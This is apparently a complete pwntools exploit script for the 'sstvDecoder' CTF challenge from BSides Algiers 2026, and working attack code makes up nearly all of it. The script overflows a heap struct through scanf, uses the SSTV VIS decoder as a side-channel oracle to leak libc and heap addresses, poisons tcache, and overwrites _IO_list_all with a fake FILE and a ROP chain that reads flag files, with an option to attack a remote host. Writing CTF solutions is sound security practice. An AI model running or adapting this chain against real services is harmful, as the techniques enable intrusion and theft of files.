#!/usr/bin/env python3
# sstvDecoder (BSides Algiers 2026) - full exploit.
#
# Bug: do_upload() calls scanf("%s") for both the file name and the notes,
# writing unbounded data into a 0x48-byte heap struct (and past it).
# There is no direct leak in the program, but sample_pixel() checks its
# *relative* sample index against nsamples while the sample pointer has
# already been advanced by the decoder, so the SSTV VIS detector can be
# used as an oracle on out-of-bounds heap/libc memory.  The exploit leaks
# the libc and heap bases with that oracle, then poisons a tcache entry to
# write a fake FILE + ROP chain over _IO_list_all and reads the flag with
# open/read/write (seccomp allows them, execve is blocked).
#
# Usage:
#   python3 solve.py                 # local, ASLR on, retries
#   python3 solve.py --no-aslr       # local, ASLR off
#   python3 solve.py --remote H:P    # remote service
#
# The local demo expects a flag file (e.g. ./flag.txt); set SSTV_BINDIR to
# the directory containing ./challenge and ./lib if it is not the default.
import os, sys, struct, math, re, random, time, argparse
import numpy as np
from pwn import process, remote, context, p16, p64, u64, ELF

context.log_level = 'error'
BINDIR = os.environ.get('SSTV_BINDIR', '/home/gabriel/CTF/sstvDecoder')
LIBC_PATH = os.path.join(BINDIR, 'lib', 'libc.so.6')


# =========================================================================
# from oracle.py
# =========================================================================
"""Exact model of the SSTV decoder math in the challenge binary."""

def trunc(x):
    # C cvttsd2si: truncate toward zero; out-of-range -> INT_MIN (0x80000000)
    if math.isnan(x) or math.isinf(x):
        return -0x80000000
    v = int(x)  # python truncates toward zero
    if v < -0x80000000 or v > 0x7fffffff:
        return -0x80000000
    return v

def to_i16(v):
    v &= 0xffff
    return v - 0x10000 if v >= 0x8000 else v

def samples_from_bytes(b):
    return [to_i16(struct.unpack_from('<H', b, i)[0]) for i in range(0, len(b)-1, 2)]

def goertzel(x, pos, window, fs, freq):
    if window <= 0:
        return 0.0
    w = 2.0 * math.pi * (freq / fs + 0.5 / window)
    coeff = 2.0 * math.cos(w)
    s_prev = 0.0
    s_prev2 = 0.0
    for i in range(window):
        v = float(x[pos + i]) if pos + i < len(x) else 0.0
        s = v + coeff * s_prev - s_prev2
        s_prev2 = s_prev
        s_prev = s
    real = s_prev - math.cos(w) * s_prev2
    imag = math.sin(w) * s_prev2
    return math.hypot(real, imag)

def find_leader(x, num_samples, fs):
    window = trunc(0.01 * fs)
    if window <= 0:
        window = 1
    pos = 0
    while num_samples > pos + window:
        m1900 = goertzel(x, pos, window, fs, 1900.0)
        m1200 = goertzel(x, pos, window, fs, 1200.0)
        if m1900 > 800.0 and m1900 > 1.5 * m1200:
            return pos
        pos += window
    return -1

def read_vis(x, num_samples, leader_pos, fs):
    vis_len = trunc(0.03 * fs)
    pos = leader_pos
    pos += trunc(0.3 * fs)
    pos += trunc(0.01 * fs)
    pos += trunc(0.3 * fs)
    pos += vis_len
    vis = 0
    for k in range(7):
        if num_samples <= pos + vis_len:
            return -1
        m1100 = goertzel(x, pos, trunc(vis_len) & 0xffffffff, fs, 1100.0)
        m1300 = goertzel(x, pos, trunc(vis_len) & 0xffffffff, fs, 1300.0)
        bit = 1 if m1100 > m1300 else 0
        vis |= bit << k
        pos += vis_len
    pos += vis_len
    pos += vis_len
    return vis

def decode_vis(x, num_samples, fs):
    lp = find_leader(x, num_samples, fs)
    if lp < 0:
        return ('no-leader', lp)
    vis = read_vis(x, num_samples, lp, fs)
    return ('vis', vis)

# =========================================================================
# from b1build.py
# =========================================================================
"""Build the B1 buffer for the vis-oracle."""

def leader_seq(fs, w, amp=30000):
    """Optimal real samples of length w maximizing |X(1900)|/|X(1200)| (goertzel half-bin)."""
    if w <= 0:
        return []
    w19 = 2*math.pi*(1900.0/fs + 0.5/w)
    w12 = 2*math.pi*(1200.0/fs + 0.5/w)
    k = np.arange(w)
    v19 = np.exp(-1j*w19*k); v12 = np.exp(-1j*w12*k)
    A = np.real(np.outer(v19, v19.conj()))
    B = np.real(np.outer(v12, v12.conj())) + np.eye(w)*1e-9
    vals, vecs = np.linalg.eig(np.linalg.solve(B, A))
    idx = int(np.argmax(np.real(vals)))
    v = np.real(vecs[:, idx])
    v = v/np.max(np.abs(v))*amp
    return [int(round(t)) for t in v]

def make_B1(S, delta, fs, K, tone_amp=16000):
    """B1 content of length S.
    P = B1+delta is the fake WAV header.
    data_start = B1 + S - 2K ; data chunk offset d = S - delta - 2K.
    Whole buffer filled with 1900 Hz tone; optimized leader written at data_start;
    header written on top.
    """
    assert S % 2 == 0
    assert delta + 0x40 < S
    d = S - delta - 2*K
    assert d >= 0x40, d
    assert (d - 0x34) % 2 == 0, (d-0x34)
    b = bytearray(S)
    for i in range(S // 2):
        v = int(tone_amp * math.sin(2*math.pi*1900.0*i/fs))
        struct.pack_into('<h', b, 2*i, max(-32768, min(32767, v)))
    ds = S - 2*K
    w = int(0.01*fs)
    if w > 0:
        for t, v in enumerate(leader_seq(fs, w)):
            struct.pack_into('<h', b, ds + 2*t, v)
    def w32(off, v):
        struct.pack_into('<I', b, off, v & 0xffffffff)
    def w16(off, v):
        struct.pack_into('<H', b, off, v & 0xffff)
    b[delta:delta+4] = b'RIFF'
    w32(delta+4, 0x1000)
    b[delta+8:delta+12] = b'WAVE'
    b[delta+0xc:delta+0x10] = b'fmt '
    w32(delta+0x10, 16)
    w16(delta+0x14, 1)
    w16(delta+0x16, 1)
    w32(delta+0x18, fs)
    w32(delta+0x1c, fs*2)
    w16(delta+0x20, 2)
    w16(delta+0x22, 16)
    b[delta+0x24:delta+0x28] = b'JUNK'
    w32(delta+0x28, d - 0x34)
    doff = delta + d - 8
    b[doff:doff+4] = b'data'
    w32(doff+4, 0xfffffff0)
    return bytes(b)

# =========================================================================
# from exploit.py
# =========================================================================
"""SSTV decoder exploit: heap leak then libc leak through the vis oracle (local ASLR-off dev)."""

context.log_level='error'

S0=0x30
S =0x808
S2=0x408
OFF_B1=0x380
OFF_B2=0xbe0
HEAPSTART=0x555555555000 if 'local' else None

class Exploit:
    def __init__(self, io, q=None):
        self.io=io; self.q=q; self.known={}; self.LS={}; self.geomcache={}
        self.heap=None
    def menu(self,c): self.io.send(str(c).encode()+b'\n')
    def recv(self): return self.io.recvuntil(b'> ')
    def upload(self, data, notes=b'hi', filename=b'f'):
        self.menu(1)
        self.io.recvuntil(b'file name: '); self.io.send(filename+b'\n')
        self.io.recvuntil(b'Enter size of wav file: '); self.io.send(str(len(data)).encode()+b'\n')
        self.io.recvuntil(b'Enter wav file data: '); self.io.send(data)
        self.io.recvuntil(b'notes: '); self.io.send(notes+b'\n')
        return self.recv()
    def convert(self,i):
        self.menu(2); self.io.recvuntil(b'slot index: '); self.io.send(str(i).encode()+b'\n')
        return self.recv()
    def unload(self,i):
        self.menu(3); self.io.recvuntil(b'slot index: '); self.io.send(str(i).encode()+b'\n')
        return self.recv()
    # ---- pointer write via overlapping fake-size chunk ----
    def write_ptr(self):
        b01=(self.q*0x1000+OFF_B2)&0xffff
        payload=bytearray(b'Q'*0x60)
        payload[0x30:0x38]=p64(0)
        payload[0x38:0x40]=p64(0x51)
        payload[0x60:0x62]=p16(b01)
        self.upload(bytes(payload), notes=b'n3')
    # ---- oracle ----
    def lseq(self,fs,w):
        if (fs,w) not in self.LS: self.LS[(fs,w)]=leader_seq(fs,w)
        return self.LS[(fs,w)]
    def tone(self,i,fs): return int(16000*math.sin(2*math.pi*1900.0*i/fs))
    def geometry(self,fs):
        if fs not in self.geomcache:
            w=trunc(0.01*fs); N=trunc(0.03*fs)
            pos0=trunc(0.3*fs)+trunc(0.01*fs)+trunc(0.3*fs)+trunc(0.03*fs)
            self.geomcache[fs]=(w,N,pos0)
        return self.geomcache[fs]
    def power(self,vals,fs,freq):
        w=2.0*math.pi*(freq/fs+0.5/len(vals)); c=2.0*math.cos(w); sp=0.0; sp2=0.0
        for s in vals:
            sn=s+c*sp-sp2; sp2=sp; sp=sn
        return math.hypot(sp-math.cos(w)*sp2, math.sin(w)*sp2)
    def leader_ok(self,fs):
        w,_,_=self.geometry(fs)
        if w<=0: return False
        v=self.lseq(fs,w)
        m19=self.power(v,fs,1900.0); m12=self.power(v,fs,1200.0)
        return m19>800.0 and m19>1.5*m12
    def window(self,fs,K,U,tail):
        w,N,pos0=self.geometry(fs)
        d=S2-2*K
        out=[]
        for t in range(N):
            rel=pos0+6*N+t
            if rel>=K:
                uu=rel-K
                if uu==U: out.append(None)
                elif uu in self.known: out.append(self.known[uu])
                else: return None
            else:
                off=d+2*rel
                if off in tail: out.append(tail[off])
                elif 0<=rel<w: out.append(self.lseq(fs,w)[rel])
                else: out.append(self.tone(rel,fs))
        return out
    def ab(self,fs,K,U,tail):
        base=self.window(fs,K,U,tail)
        if base is None or None not in base: return None
        vp=[i for i,v in enumerate(base) if v is None]
        def build(xv):
            v=list(base)
            for t in vp: v[t]=xv
            return v
        v0=build(0); v1=build(1)
        d0=self.power(v0,fs,1100.0)**2-self.power(v0,fs,1300.0)**2
        d1=self.power(v1,fs,1100.0)**2-self.power(v1,fs,1300.0)**2
        alpha=d1-d0; beta=d0
        if alpha==0: return None
        return alpha,beta,-beta/alpha
    def tune(self,fs,K,U,target):
        w,N,pos0=self.geometry(fs)
        M=min(N-1,max(0,K-(pos0+6*N)))
        if M<4: return None
        t=np.arange(M)
        w1=2*math.pi*(1100.0/fs+0.5/N); w2=2*math.pi*(1300.0/fs+0.5/N)
        Mm=np.array([np.cos(w1*t),-np.sin(w1*t),np.cos(w2*t),-np.sin(w2*t)])
        d=(S2-2*K)+2*(pos0+6*N)
        c=20000.0; d2=2*target
        best=None
        for it in range(10):
            A1=c*np.exp(1j*(w1*M)); A2=(c+d2)*np.exp(1j*(w2*M+math.pi))
            bvec=np.array([A1.real,A1.imag,A2.real,A2.imag])
            sol,*_=np.linalg.lstsq(Mm,bvec,rcond=None)
            si=np.clip(np.round(sol),-32768,32767).astype(int)
            tail={d+2*t_:int(si[t_]) for t_ in range(M)}
            r=self.ab(fs,K,U,tail)
            if not r: return None
            alpha,beta,tt=r
            if best is None or abs(tt-target)<abs(best[1]-target): best=(alpha,tt,tail)
            if abs(tt-target)<0.01: break
            d2+=2*(target-tt)
            if abs(d2)>2*c: break
        return best
    def build_B2(self,fs,K,tail):
        b=bytearray(S2); d=S2-2*K
        assert d>=0x40 and (d-0x34)%2==0
        def w32(o,v): struct.pack_into('<I',b,o,v&0xffffffff)
        def w16(o,v): struct.pack_into('<H',b,o,v&0xffff)
        b[0:4]=b'RIFF'; w32(4,0x200); b[8:12]=b'WAVE'
        b[0xc:0x10]=b'fmt '; w32(0x10,16); w16(0x14,1); w16(0x16,1)
        w32(0x18,fs); w32(0x1c,fs*2); w16(0x20,2); w16(0x22,16)
        b[0x24:0x28]=b'JUNK'; w32(0x28,d-0x34)
        b[d-8:d-4]=b'data'; w32(d-4,0xfffffff0)
        for i in range(d//2, S2//2):
            struct.pack_into('<h',b,2*i,max(-32768,min(32767,self.tone(i,fs))))
        w_,N_,p_=self.geometry(fs)
        for t,v in enumerate(self.lseq(fs,w_)):
            struct.pack_into('<h',b,d+2*t,v)
        for off,v in tail.items():
            struct.pack_into('<h',b,off,v)
        return bytes(b),d
    def do_query(self,fs,K,tail):
        content,_=self.build_B2(fs,K,tail)
        self.unload(2)
        self.upload(content, notes=b'n2')
        out=self.convert(1)
        m=re.search(rb'vis=(-?\d+)',out)
        if m: return int(m.group(1))
        if b'decoded successfully' in out or b'no complete scan lines' in out: return 8
        if b'could not find SSTV header' in out: return 'noleader'
        if b'invalid wav file' in out: return 'invalidwav'
        return 'dead'
    def recover(self,U,verbose=True):
        lo,hi=-32768,32767
        rng=random.Random(7+U)
        for step in range(24):
            if lo>=hi: break
            target=math.floor((lo+hi)/2)+0.5
            fsc=list(range(200,571)); rng.shuffle(fsc)
            best=None
            for fs in fsc:
                if not self.leader_ok(fs): continue
                w,N,pos0=self.geometry(fs)
                K=pos0+7*N-1-U
                if K<=0 or S2-2*K<0x40 or (S2-2*K-0x34)%2: continue
                if (S-(S2-2*K))//2<=pos0+7*N: continue
                r=self.tune(fs,K,U,target)
                if not r: continue
                alpha,t,tail=r
                if abs(alpha)<50 or not (lo<t<hi+1): continue
                score=abs(t-target)
                if best is None or score<best[0]: best=(score,fs,K,t,alpha,tail)
            if best is None:
                if verbose: print(f'  no query ({lo},{hi})',flush=True)
                break
            _,fs,K,t,alpha,tail=best
            vis=self.do_query(fs,K,tail)
            bit=(vis>>6)&1 if isinstance(vis,int) and vis!=8 else (0 if vis==8 else None)
            if verbose:
                print(f'  U={U} step={step} fs={fs} t={t:.3f} a={alpha:.0f} vis={vis} bit={bit} int=({lo},{hi})',flush=True)
            if bit is None: break
            if (alpha>0)==bool(bit): lo=max(lo,int(math.floor(t))+1)
            else: hi=min(hi,int(math.floor(t)))
        return lo,hi

def start_local():
    ld=os.path.join(BINDIR,'lib/ld-linux-x86-64.so.2')
    cmd=[ld,'--library-path',os.path.join(BINDIR,'lib'),os.path.join(BINDIR,'challenge')]
    if os.environ.get('SSTV_ASLR') != '1':
        cmd=['setarch',os.uname().machine,'-R']+cmd
    return process(cmd)

def setup(e,b1data):
    e.upload(b'A'*S0,notes=b'n0')
    e.upload(b1data,notes=b'n1')
    e.upload(b'C'*S2,notes=b'n2')
    e.unload(0)
    e.upload(b'D'*S0,notes=b'P'*0x20+p64(0x71))
    e.unload(0)

def calibrate(e):
    content,d=e.build_B2(300,300,{})
    x=samples_from_bytes(content)+[0]*0x1000
    ns=(S-d)//2
    lp=find_leader(x,ns,300)
    exp=read_vis(x,ns,lp,300)
    print('calibration expected vis',exp,'lp',lp,flush=True)
    for g in range(15,-1,-1):
        e.q=g; e.write_ptr()
        v=e.do_query(300,300,{})
        print(' g',g,'vis',v,flush=True)
        if v==exp: return g
        e.unload(0)
    return None

# =========================================================================
# from varprobe.py
# =========================================================================
"""Resolve the ambiguous sample using windows ending at a later known sample."""

def window_var(self, fs, K, var, known, j, tail=None):
    tail = tail or {}
    w,N,pos0=self.geometry(fs)
    d=S2-2*K
    out=[]
    for t in range(N):
        rel=pos0+j*N+t
        if rel>=K:
            uu=rel-K
            if uu==var: out.append(None)
            elif uu in known: out.append(known[uu])
            else: return None
        else:
            off=d+2*rel
            if off in tail: out.append(tail[off])
            elif 0<=rel<w: out.append(self.lseq(fs,w)[rel])
            else: out.append(self.tone(rel,fs))
    return out
Exploit.window_var=window_var

def ab_var(self, fs, K, var, known, j, tail=None):
    base=self.window_var(fs,K,var,known,j,tail)
    if base is None or None not in base: return None
    vp=[i for i,v in enumerate(base) if v is None]
    def build(xv):
        v=list(base)
        for t in vp: v[t]=xv
        return v
    v0=build(0); v1=build(1)
    d0=self.power(v0,fs,1100.)**2-self.power(v0,fs,1300.)**2
    d1=self.power(v1,fs,1100.)**2-self.power(v1,fs,1300.)**2
    alpha=d1-d0; beta=d0
    if alpha==0: return None
    return alpha,beta,-beta/alpha
Exploit.ab_var=ab_var

def recover_var(self, var, align, known, lo, hi, verbose=True, seed=3):
    """binary search known[var] using windows aligned to end at 'align' (align >= var)."""
    rng=random.Random(seed)
    for step in range(24):
        if lo>=hi: break
        target=math.floor((lo+hi)/2)+0.5
        fsc=list(range(200,578)); rng.shuffle(fsc)
        best=None
        for fs in fsc[:150]:
            if not self.leader_ok(fs): continue
            w,N,pos0=self.geometry(fs)
            K=pos0+( (align-pos0)//N + 1 )*N - 1 - align  # window j ends at align
            # choose j such that window end = align: pos0+(j+1)N-1 = align
            if (align - pos0 + 1) % N != 0: continue
            j=(align-pos0+1)//N - 1
            if j<0 or j>6: continue
            K=pos0+(j+1)*N-1-align
            if K<=0 or S2-2*K<0x40 or (S2-2*K-0x34)%2: continue
            if (S2-2*K)+2*w>S2: continue
            if (S-(S2-2*K))//2<=pos0+7*N: continue
            r=self.ab_var(fs,K,var,known,j,{})
            if not r: continue
            alpha,beta,t=r
            if abs(alpha)<100 or not (lo<t<hi+1): continue
            score=abs(t-target)
            if best is None or score<best[0]: best=(score,fs,K,j,t,alpha)
        if best is None:
            if verbose: print(f'  var={var} no query ({lo},{hi})',flush=True)
            break
        _,fs,K,j,t,alpha=best
        vis=self.do_query(fs,K,{})
        if isinstance(vis,int) and vis!=8: bit=(vis>>j)&1
        elif vis==8: bit=1 if j==3 else 0
        else: bit=None
        if verbose:
            print(f'  var={var} align={align} step={step} fs={fs} j={j} t={t:.2f} a={alpha:.0f} vis={vis} bit={bit} int=({lo},{hi})',flush=True)
        if bit is None: break
        if (alpha>0)==bool(bit): lo=max(lo,int(math.floor(t))+1)
        else: hi=min(hi,int(math.floor(t)))
    return lo,hi
Exploit.recover_var=recover_var

# =========================================================================
# from final.py
# =========================================================================
"""SSTV decoder - full exploit."""

context.log_level='error'

SYSCALL_RET = 0x99096
POP_RDI     = 0x10c08d
POP_RSI     = 0x110b7d
POP_RAX     = 0xdd337
POP_RSP     = 0x3c068
POP_RDX_ADD = 0x144d0a
RET         = 0x10c08e
SETCONTEXT  = 0x4a960
WFILE_JUMPS = 0x203228
IO_LIST_ALL = 0x2054c0
UNSORTED_OFF= 0x204b20

class Retry(Exception): pass

def make_w_notes():
    n = bytearray(b'Z'*0x438)
    struct.pack_into('<Q', n, 0x20, 0x411)
    struct.pack_into('<Q', n, 0x430, 0x421)
    return bytes(n)

def calibrate_q(e):
    content,d=e.build_B2(300,300,{})
    x=samples_from_bytes(content)+[0]*0x1000
    ns=(S-d)//2
    lp=find_leader(x,ns,300)
    exp=read_vis(x,ns,lp,300)
    for g in range(15,-1,-1):
        e.q=g; e.write_ptr()
        v=e.do_query(300,300,{})
        if v==exp:
            return g
        e.unload(0)
    return None

def leak_pointers(e):
    e.unload(0)
    wdata=bytearray(0x500)
    struct.pack_into('<Q', wdata, 0x418, 0x21)
    struct.pack_into('<Q', wdata, 0x438, 0x1)
    e.upload(bytes(wdata), notes=b'nw')
    notes=make_w_notes()
    e.unload(2)
    content,d=e.build_B2(300,300,{})
    e.upload(content, notes=notes)
    e.unload(0)
    e.write_ptr()
    e.known={0:0x421,1:0,2:0,3:0}
    libc_s=[]
    force=int(os.environ.get('LIBC_U6','-1'))
    for U in range(4,8):
        lo,hi=e.recover(U)
        if lo!=hi:
            if U==6 and lo<=force<=hi:
                lo=hi=force
            else:
                raise Retry(f'libc U{U} ambiguous ({lo},{hi})')
        e.known[U]=lo; libc_s.append(lo)
    libc_fd=sum((libc_s[i]&0xffff)<<(16*i) for i in range(4))
    libc_base=libc_fd-UNSORTED_OFF
    if libc_base & 0xfff: raise Retry('libc not aligned')
    e.unload(0)
    e.upload(b'H'*0x108, notes=b'nh')
    e.unload(0)
    e.write_ptr()
    e.known={0:0x111,1:0,2:0,3:0}
    heap_s=[]
    for U in range(4,8):
        lo,hi=e.recover(U)
        if lo!=hi: raise Retry(f'heap U{U} ambiguous ({lo},{hi})')
        e.known[U]=lo; heap_s.append(lo)
    heap_fd=sum((heap_s[i]&0xffff)<<(16*i) for i in range(4))
    heap_base=heap_fd<<12
    if heap_base & 0xfff: raise Retry('heap not aligned')
    return libc_base, heap_base

def build_payload(L,H):
    W2 = H + 0x1500
    fp = W2 + 0x30
    WD = W2 + 0x150
    WV = W2 + 0x1a0
    CHAIN = W2 + 0x300
    FLDENV = fp + 0x180
    MXCSR = fp + 0x1c0
    LOCK = W2 + 0x800
    BUF = W2 + 0x900
    SCRATCH = W2 + 0x940
    paths = [b'/flag',b'flag',b'/flag.txt',b'./flag.txt',b'/home/ctf/flag',b'/tmp/flag']
    PATHS = [W2 + 0x820 + 0x20*i for i in range(len(paths))]
    target = L + IO_LIST_ALL - 0x100
    buf=bytearray(0x1000)
    def put(addr,data):
        o=addr-W2; buf[o:o+len(data)]=data
    def q(addr,val): put(addr,p64(val))
    q(fp+0x00,0); q(fp+0x20,0); q(fp+0x28,1)
    q(fp+0x68,(-100)&0xffffffffffffffff)
    q(fp+0x70,PATHS[0]); q(fp+0x78,0); q(fp+0x80,0)
    q(fp+0x88,LOCK); q(fp+0x98,0)
    q(fp+0xa0,WD); q(fp+0xa8,L+RET)
    q(fp+0xc0,0); q(fp+0xd8,L+WFILE_JUMPS); q(fp+0xe0,FLDENV)
    struct.pack_into('<I',buf,MXCSR-W2,0x1f80)
    struct.pack_into('<I',buf,FLDENV-W2,0x037f)
    q(WD+0x00,L+POP_RSP); q(WD+0x08,CHAIN); q(WD+0x18,0); q(WD+0x30,0); q(WD+0xe0,WV)
    q(WV+0x68,L+SETCONTEXT)
    for i,p in enumerate(paths): put(PATHS[i],p+b'\x00')
    chain=[]
    chain += [L+POP_RAX,257,L+SYSCALL_RET]
    chain += [L+POP_RAX,SCRATCH,L+POP_RDX_ADD,0x100,
              L+POP_RAX,0,L+POP_RDI,3,L+POP_RSI,BUF,L+SYSCALL_RET,
              L+POP_RAX,1,L+POP_RDI,1,L+POP_RSI,BUF,L+SYSCALL_RET]
    for i in range(1,len(paths)):
        chain += [L+POP_RDI,(-100)&0xffffffffffffffff,L+POP_RSI,PATHS[i],L+POP_RAX,257,L+SYSCALL_RET,
                  L+POP_RAX,SCRATCH,L+POP_RDX_ADD,0x100,
                  L+POP_RAX,0,L+POP_RDI,3,L+POP_RSI,BUF,L+SYSCALL_RET,
                  L+POP_RAX,1,L+POP_RDI,1,L+POP_RSI,BUF,L+SYSCALL_RET]
    for i,g in enumerate(chain): q(CHAIN+8*i,g)
    elf=ELF(LIBC_PATH, checksec=False)
    raw=elf.read(IO_LIST_ALL-0x100, 0x108)
    mask='111111011111111111111111111110000'
    tgt=bytearray()
    for i in range(0,0x108,8):
        v=int.from_bytes(raw[i:i+8],'little')
        if i//8 < len(mask) and mask[i//8]=='1':
            v=(v+L)&0xffffffffffffffff
        tgt += p64(v)
    struct.pack_into('<Q', tgt, 0x100, fp)
    return bytes(buf), target, bytes(tgt)

def run_final(e, L, H):
    payload, target, target_payload = build_payload(L,H)
    H_user = H + 0xff0
    poison = target ^ (H_user >> 12)
    pb = p64(poison)
    if any(c in b'\x09\x0a\x0b\x0c\x0d\x20' for c in pb[:7]):
        raise Retry('poison has whitespace')
    dbg=os.environ.get('DBG')
    def op(name, fn, *a, **k):
        r = fn(*a, **k)
        if dbg: print('OP', name, repr(r[:50]) if isinstance(r,(bytes,bytearray)) else '', flush=True)
        return r
    # R1: malloc H
    op('u0', e.unload, 0)
    op('mH', e.upload, b'X'*0x108, notes=b'nx')
    # R2: free slot2, malloc C2 from unsorted remainder
    op('u2', e.unload, 2)
    op('mC2', e.upload, b'C'*0x108, notes=b'nc')
    # R3: free C2
    op('u2b', e.unload, 2)
    # R4: free H  -> H (head) -> C2
    op('u0b', e.unload, 0)
    # R5: allocate W2 from top, poison H->fd via notes
    notes = bytearray(b'Q'*0xd30)
    notes[0xd28:0xd30] = pb
    op('upW2', e.upload, payload, notes=bytes(notes))
    # R6: malloc#1 -> H, entries=target
    op('m1', e.upload, b'J'*0x108, notes=b'nj')
    # R7: malloc#2 -> target
    op('u0c', e.unload, 0)
    op('m2', e.upload, target_payload, notes=b'nk')
    return

def exploit_once(io, q_hint=None):
    e=Exploit(io)
    setup(e, make_B1(S,0x200,1000,400))
    q=calibrate_q(e)
    if q is None: raise Retry('calibration failed')
    e.q=q
    L,H = leak_pointers(e)
    run_final(e, L, H)
    e.menu(4)
    data=io.recvall(timeout=5)
    return q,L,H,data

class Tee:
    def __init__(self, io, path):
        self.io=io; self.buf=bytearray(); self.path=path
    def send(self,d):
        self.buf+=d
        if len(self.buf) > 200000:
            self.buf=self.buf[-100000:]
        return self.io.send(d)
    def recvuntil(self,*a,**k): return self.io.recvuntil(*a,**k)
    def recvall(self,*a,**k): return self.io.recvall(*a,**k)
    def menu(self,c): pass
    def close(self): open(self.path,'wb').write(bytes(self.buf))


# ---------------------------------------------------------------------------
# driver
# ---------------------------------------------------------------------------


def attempt(io, verbose=True):
    io.recvuntil(b'> ')
    e = Exploit(io)
    setup(e, make_B1(S, 0x200, 1000, 400))
    q = calibrate_q(e)
    if q is None:
        raise Retry('calibration failed')
    e.q = q
    L, H = leak_pointers(e)
    if verbose:
        print(f'[*] q={q} libc={L:#x} heap={H:#x}', flush=True)
    run_final(e, L, H)
    e.menu(4)
    data = io.recvall(timeout=8)
    return data


def main():
    ap = argparse.ArgumentParser(description='sstvDecoder exploit')
    ap.add_argument('--remote', metavar='HOST:PORT', help='remote service')
    ap.add_argument('--no-aslr', dest='aslr', action='store_false',
                    help='run the local target under setarch -R')
    ap.add_argument('--tries', type=int, default=20)
    args = ap.parse_args()
    os.environ['SSTV_ASLR'] = '1' if args.aslr else '0'
    for i in range(args.tries):
        try:
            if args.remote:
                host, port = args.remote.rsplit(':', 1)
                io = remote(host, int(port))
            else:
                io = start_local()
            data = attempt(io)
            m = re.search(rb'[A-Za-z0-9_]+\{[^}]{4,}\}', data)
            if m:
                print('[+] FLAG:', m.group(0).decode(errors='replace'), flush=True)
                return 0
            print(f'[-] attempt {i}: no flag, tail={data[-120:]!r}', flush=True)
        except Retry as ex:
            print(f'[-] attempt {i}: retry ({ex})', flush=True)
        except Exception as ex:
            print(f'[-] attempt {i}: {type(ex).__name__} {ex}', flush=True)
        time.sleep(0.2)
    return 1


if __name__ == '__main__':
    sys.exit(main())
